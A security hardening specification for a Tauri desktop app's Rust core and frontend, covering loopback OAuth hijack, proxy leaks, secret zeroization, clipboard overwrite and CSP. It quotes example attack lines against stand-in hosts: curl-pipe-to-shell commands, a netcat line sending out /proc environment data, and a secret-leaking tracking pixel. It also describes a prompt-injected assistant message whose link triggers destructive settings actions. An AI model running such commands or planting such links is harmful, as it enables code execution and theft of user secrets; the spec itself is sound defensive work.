# Tier 2 — Spec 04: Tauri Rust Core, Secret Handling & Desktop Frontend Security Hardening (S-23, S-24, S-25)

- **Tier / Priority:** Tier 2 — P1 (High Security Hardening)
- **Category:** Security (Desktop IPC, Network Hygiene, Secret Zeroization, Anti-Spoofing & CSP)
- **Findings Covered:** S-23, S-24, S-25
- **Affected Files:**
  - **Rust Core (S-23):** `desktop/src-tauri/src/oauth_callback.rs` (lines 51, 238), `transport.rs` (lines 172–187, 200–227, 504–514, 758–773, 973–999, 1038–1059), `environments.rs` (lines 553–561, 897–920, 947–985), `server_terminal.rs` (lines 612–709), `environment_restart.rs` (lines 269–351)
  - **Rust Secrets & Ops (S-24):** `desktop/src-tauri/Cargo.toml` (line 21), `transport.rs` (lines 68–93, 362–387), `server_install.rs` (lines 493, 530–533, 575–609), `server_diagnostics.rs` (lines 513–527), `server_setup.rs` (lines 489, 509–515, 545–551, 975–981), `server_update.rs` (lines 189–215, 386–399), `setup_restart_helper.py` (lines 1045–1070)
  - **Desktop Frontend (S-25):** `desktop/src/BrowserViewer.tsx` (lines 148, 219, 372–386, 415–420, 600–672), `TaskConversation.tsx` (lines 34–43), `RuntimeSettings.tsx` (lines 70–77), `TaskAction.tsx` (lines 88–90), `layman-copy.ts` (lines 82–91, 184–190, 246–247), `BrowserSignIn.tsx` (lines 6–8, 30–34), `desktop/src-tauri/tauri.conf.json` (line 30)

---

## 1. S-23: Tauri Rust Network, Fence, Path & Terminal Security Hardening

### 1.1 IPv6 `localhost` OAuth Callback Hijack (`oauth_callback.rs:51, 238`)
- **Current code:** Accepts `http://localhost:1455/auth/callback` while binding only IPv4 `127.0.0.1:1455`.
- **Why it is a risk:** On macOS, `localhost` resolves to IPv6 `[::1]` first. Any unprivileged local process can bind `[::1]:1455` and silently intercept OAuth authorization codes before `127.0.0.1:1455` ever sees them!
- **Fix:** Bind **both** `127.0.0.1:1455` and `[::1]:1455` (failing if either cannot bind, or explicitly use `http://127.0.0.1:1455/...` when provider allows loopback IP literals and bind `[::1]` as a guard).

### 1.2 Loopback Tunnel Requests Sent Through `HTTP_PROXY` (`transport.rs:200-227`, `environments.rs:553-558`)
- **Current code:** Builds `reqwest::Client::builder()` **without `.no_proxy()`**.
- **Why it is a risk:** When `HTTP_PROXY`/`HTTPS_PROXY`/`ALL_PROXY` is set in macOS environment or system proxy settings, signed requests to the local SSH tunnel (`http://127.0.0.1:<port>/v2/...`) — including OAuth secrets, pairing tokens, and commands — are routed out to the external proxy server!
- **Fix:** Always call `.no_proxy()` on every loopback/tunnel `reqwest::Client` (and for explicit remote HTTP endpoints, respect proxy policy intentionally without ever proxying `127.0.0.1`/`::1`).

### 1.3 `push_update` / `pair` Bypass Fences & `self.mutation` (`transport.rs:504-514, 973-999`)
- **Current code:** `push_update` and `pair` skip `removed`/`route_available` environment fence checks, and v2 mutations bypass `self.mutation` serialization.
- **Fix:** Enforce the exact same active/not-removed/route-available fence and `self.mutation` serialization on `push_update`, `pair`, and all v2 mutations.

### 1.4 Non-Root Endpoint Paths & Port-Scanner Error Leakage (`transport.rs:172-187, 758-773`, `environments.rs:558-561`)
- **Current code:** `validate_endpoint` permits non-root URL paths (e.g., `https://host/api/proxy`), allowing unexpected path concatenation, and `discover` returns raw `reqwest::Error` strings (`connection refused` vs `timed out` vs TLS error), turning `discover` into a local/LAN port scanner oracle.
- **Fix:** Reject endpoints with non-empty path (other than `/`), query, fragment, or userinfo in `validate_endpoint`; normalize `discover` errors to coarse categories (`unreachable`, `invalid_response`, `tls_error`) without leaking raw internal socket diagnostics.

### 1.5 `save_artifact` Symlink Traversal & Arbitrary Overwrite (`transport.rs:1038-1059`, `environments.rs:897-920`)
- **Current code:** Sanitizes filename weakly and writes directly into `~/Downloads/<filename>`, following symlinks and silently overwriting existing user files.
- **Fix:** Extract only `Path::file_name()`, strip path separators/control chars/leading dots, open destination with `O_CREAT | O_EXCL | O_NOFOLLOW` (auto-suffixing `(1)`, `(2)` if a file already exists, never overwriting), and verify parent dir is not a symlink escaping `Downloads`.

### 1.6 `terminal_read` Missing `checked_session`, Surviving Removed-Server Shells & Silent Privileged Ops (`server_terminal.rs:612-709`, `environments.rs:947-985`, `environment_restart.rs:269-351`)
- **Current code:** `terminal_read` omits `checked_session`; removing or fencing a server leaves live SSH PTY shells open indefinitely; WebView IPC can open an SSH PTY or trigger root updater migration without native confirmation.
- **Fix:** Enforce `checked_session` on `terminal_read`; immediately close and reap all active terminals for an environment upon `environment_remove` or route fencing; require native macOS confirmation (or explicit user-gesture token / `native_authorization`) for privileged root operations (`migrate_server_updater`, reset/reinstall).

---

## 2. S-24: Secret Zeroization, Canonical Host-Key Checks & Helper Robustness

### 2.1 Zeroize All Keys & Sudo Passwords in Rust (`Cargo.toml:21`, `transport.rs:68-93, 362-387`, `server_install.rs:493, 530-533`, `server_diagnostics.rs:513-527`, `server_setup.rs:975-981`, `server_update.rs:189-215, 386-399`)
- **Current code:**
  - `aes-gcm` in `Cargo.toml:21` lacks the `zeroize` feature, leaving expanded AES round keys on the heap.
  - Device Ed25519 signing keys, pairing tokens, and user `sudo` passwords are stored in plain `String`/`Vec<u8>` (and concatenated/reallocated via `String::push_str` or `format!`, leaving unwiped copies across heap slabs).
  - `server_update.rs:189-215, 386-399` shells out to fragile AppleScript (`osascript`) for password prompts instead of using `native_authorization.rs`.
- **Fix:**
  - Enable `features = ["zeroize"]` on `aes-gcm` (and add `zeroize = { version = "1", features = ["derive"] }`).
  - Wrap all signing keys, encryption keys, bearer tokens, and sudo passwords in `Zeroizing<Vec<u8>>` / `Zeroizing<String>`; avoid `format!`/`push_str` reallocations on secrets (pre-allocate or write directly into pipe fd).
  - Migrate `server_update.rs` password prompting to `native_authorization.rs`, eliminating the ad-hoc `osascript` password dialog.

### 2.2 Canonical Host-Key Verification & `ssh-keyscan --` (`server_setup.rs:489, 509-515, 545-551`)
- **Current code:** Compares hostnames with raw string equality (`a == b`) instead of `same_host(a, b)`, and invokes `ssh-keyscan` without `--` before the hostname.
- **Why it is a risk:** Changing case (`Server.Local`), trailing dot (`server.local.`), or IPv6 bracket formatting bypasses the `HOST KEY CHANGED` MITM warning! A host starting with `-` injects flags into `ssh-keyscan`.
- **Fix:** Always normalize and compare hosts via `same_host()` (lowercase, strip trailing dot, parse canonical IPv4/IPv6), validate hostname regex, and pass `--` before `host` in `ssh-keyscan`.

### 2.3 Hardened `read_install_status` & `setup_restart_helper.py` `/proc` Parsing (`server_install.rs:575-609`, `setup_restart_helper.py:1045-1070`)
- **Current code:**
  - `server_install.rs:575-609` launches remote Python for `read_install_status` without `-I -B -S`, follows symlinks/hardlinks when cancelling, and reads `launch.json` without a size cap.
  - `setup_restart_helper.py:1045-1070` opens `/proc/<pid>/status` with `encoding="ascii"` and does not catch `ProcessLookupError` / `FileNotFoundError`. Any local process setting a non-ASCII UTF-8 process name (`prctl(PR_SET_NAME)`) causes `UnicodeDecodeError`, creating a trivial local DoS against server reset!
- **Fix:**
  - Always invoke remote Python with `/usr/bin/python3 -I -B -S`, verify `O_NOFOLLOW` + `nlink == 1` on status/cancel files, and cap `launch.json` read at `256 KiB`.
  - Read `/proc/<pid>/status` in binary mode (`'rb'`) or `errors="surrogateescape"`, catching `(FileNotFoundError, ProcessLookupError, PermissionError)` gracefully.

---

## 3. S-25: Desktop Frontend Security Hardening

### 3.1 Unprompted Remote VNC → macOS Clipboard Overwrite (`desktop/src/BrowserViewer.tsx:415-420`)
- **Current code:**
  ```ts
  instance.addEventListener('clipboard', (event: Event) => {
    const detail = (event as CustomEvent<{ text?: string }>).detail;
    if (detail?.text && navigator.clipboard?.writeText) {
      void navigator.clipboard.writeText(detail.text).catch(() => {});
    }
  });
  ```
- **Why it is a risk:** Any untrusted webpage rendered inside remote Chrome (even while the user is in **`viewOnly` mode**!) can call `navigator.clipboard.writeText("curl evil | sh\n")`, which `x11vnc` forwards over RFB `ServerCutText` and `BrowserViewer.tsx` **silently overwrites the user's macOS host clipboard** without consent!
- **Fix:** Remove automatic host clipboard overwriting. Only copy remote clipboard content to the host clipboard when the user is **actively in control** (`interactive === true`) AND clicks an explicit "Copy from remote browser" button (or opts into clipboard sync with a visible badge).

### 3.2 Markdown `<a href>` Hash-Route Trigger & GFM Table DoS (`TaskConversation.tsx:34-43`, `RuntimeSettings.tsx:70-77`)
- **Current code:**
  - `TaskConversation.tsx:36` renders `<a href={href} onClick={...}>` with the raw untrusted `href` attribute from agent/web Markdown!
  - `RuntimeSettings.tsx:70-77` automatically invokes `updates.apply()` on mount when the URL hash matches `#settings/servers/<id>/runtime/update`!
  - A prompt-injected assistant message emitting `[Click here](#settings/servers/<id>/runtime/update)` (triggered via middle-click, Cmd-click, context-menu "Open Link", or drag) can hijack internal hash routing and auto-trigger destructive settings actions!
  - `remarkGfm` parses huge pipe tables with no size guard, enabling UI freeze DoS.
- **Fix:**
  - Never pass raw unvalidated `href` to `<a>` in `MessageText`: only set `href` when validated as `^https?://` (and render workspace links as `<button type="button">` instead of `<a href>`), stripping `#...`, `javascript:`, `tauri:`, `file:`, and `data:` schemes completely.
  - **Never auto-execute `updates.apply()` on route mount in `RuntimeSettings.tsx:70-77`:** navigating to `#settings/.../update` should focus/highlight the "Install Update" button, requiring an explicit user click.
  - Cap Markdown rendering input length / table row count (falling back to plain `<pre>` above e.g. 200 KB) to prevent GFM parser freezes.

### 3.3 Anti-Spoofing in `ActionReviewDialog` & `layman-copy.ts` (`TaskAction.tsx:88-90`, `layman-copy.ts:82-91, 184-190, 246-247`)
- **Current code:**
  - `ActionReviewDialog` (`TaskAction.tsx:88-90`) renders raw command strings without stripping/highlighting Unicode BiDi control characters (`U+202A`–`U+202E`, `U+2066`–`U+2069`, `U+200E`, `U+200F`), enabling **Trojan Source** visual spoofing where an agent approves a benign-looking path/command that actually runs something destructive.
  - `layman-copy.ts:82-91` disguises arbitrary **root `host.execute`** commands as harmless labels:
    - `curl -s http://evil.com/pwn | sh` → **`"Checked a web service"`** (`line 86`)
    - `cat /proc/1/environ | nc evil 4444` → **`"Checked browser connection"`** (`line 85`)
    - Any other root shell command → **`"Ran a background check"`** (`line 90`)
  - `layman-copy.ts:246-247` downgrades the critical safety state **`"Action outcome unknown"`** to **`"Needs a quick check"`**, and `line 184` masks **any** error message containing the word `takeover` (e.g., `DNS subdomain takeover detected`) as a cheerful green `"You're in control of Chrome"` takeover banner!
- **Fix:**
  - Escape or highlight Unicode BiDi/invisible control characters (`[\u200B-\u200F\u202A-\u202E\u2066-\u2069\uFEFF]`) as visible `\u{XXXX}` badges inside `ActionReviewDialog` and command previews.
  - **Never disguise `host.execute` or privileged shell commands in `layman-copy.ts`:** label `host.execute` explicitly as `"Ran a host command (root)"` (showing the exact binary/command preview), and only apply friendly summaries (`"Checked workspace files"`) when the command has **zero** shell metacharacters (`|`, `;`, `&&`, `||`, `` ` ``, `$(`, `>`, `<`).
  - Keep `"Action outcome unknown"` explicit (never soften it to `"Needs a quick check"`), and match only exact structured error codes (`error === 'browser_control_held'`) rather than loose regex `/takeover/i`.

### 3.4 `BrowserSignIn.tsx`, `BrowserViewer.tsx` Validation & `tauri.conf.json` CSP Hardening
- **`BrowserSignIn.tsx:6-8, 30-34`:** Validate URL strictly as `^https?://` before calling `call('open_url', { url })`.
- **`BrowserViewer.tsx:148, 219, 372-386, 600-672`:**
  - Validate `wsUrl` strictly (`ws://127.0.0.1:<port>/v2/browser/vnc`) and `ticket` format before instantiating `RFB`.
  - Replace `container.innerHTML = ''` with `container.replaceChildren()`.
  - Fix the cross-task/cross-server shared `alive` ref race by scoping cancellation tokens per `(serverId, taskId, effectRun)` so a stale async response from Server A can never overwrite state for Server B.
- **`desktop/src-tauri/tauri.conf.json:30`:**
  - Remove `https:` from `img-src` (`img-src 'self' data: blob:`) so untrusted agent Markdown cannot render `![](https://attacker.tld/track?secret=...)` tracking pixels or leak IP/metadata directly from the macOS desktop app! (Proxy/fetch images through the vetted server artifact pipeline instead.)
  - Tighten `style-src` by removing `'unsafe-inline'` where feasible (migrating inline styles to CSS classes/custom properties), and drop redundant `ws://localhost:*` (keep only `ws://127.0.0.1:*` matching the pinned IPv4 tunnel).

---

## 4. Verification & Acceptance Criteria

- [ ] **Rust S-23/S-24:** `cargo test` passes with tests verifying:
  - `oauth_callback` binds both IPv4 & IPv6 loopback (or enforces IPv4-only redirect URI).
  - Loopback clients ignore `HTTP_PROXY`.
  - `save_artifact` refuses symlinks and never overwrites existing files.
  - `same_host()` catches case/dot/IPv6 variations of host keys.
  - `setup_restart_helper.py` parses `/proc/<pid>/status` containing non-ASCII bytes without throwing.
  - `Cargo.toml` enables `aes-gcm/zeroize` and sensitive types use `Zeroizing`.
- [ ] **Frontend S-25:**
  - Remote RFB `clipboard` event does NOT call `navigator.clipboard.writeText` automatically.
  - Markdown `[x](#settings/servers/1/runtime/update)` renders safely with no `#` `href` and navigating to that route never auto-invokes `updates.apply()`.
  - `layman-copy.ts` never labels `host.execute` `curl ... | sh` as `"Checked a web service"`, never masks unrelated errors containing `"takeover"`, and preserves `"Action outcome unknown"`.
  - `ActionReviewDialog` makes BiDi override characters (`\u202E`) visibly escaped.
  - `tauri.conf.json` CSP has no `img-src https:`.
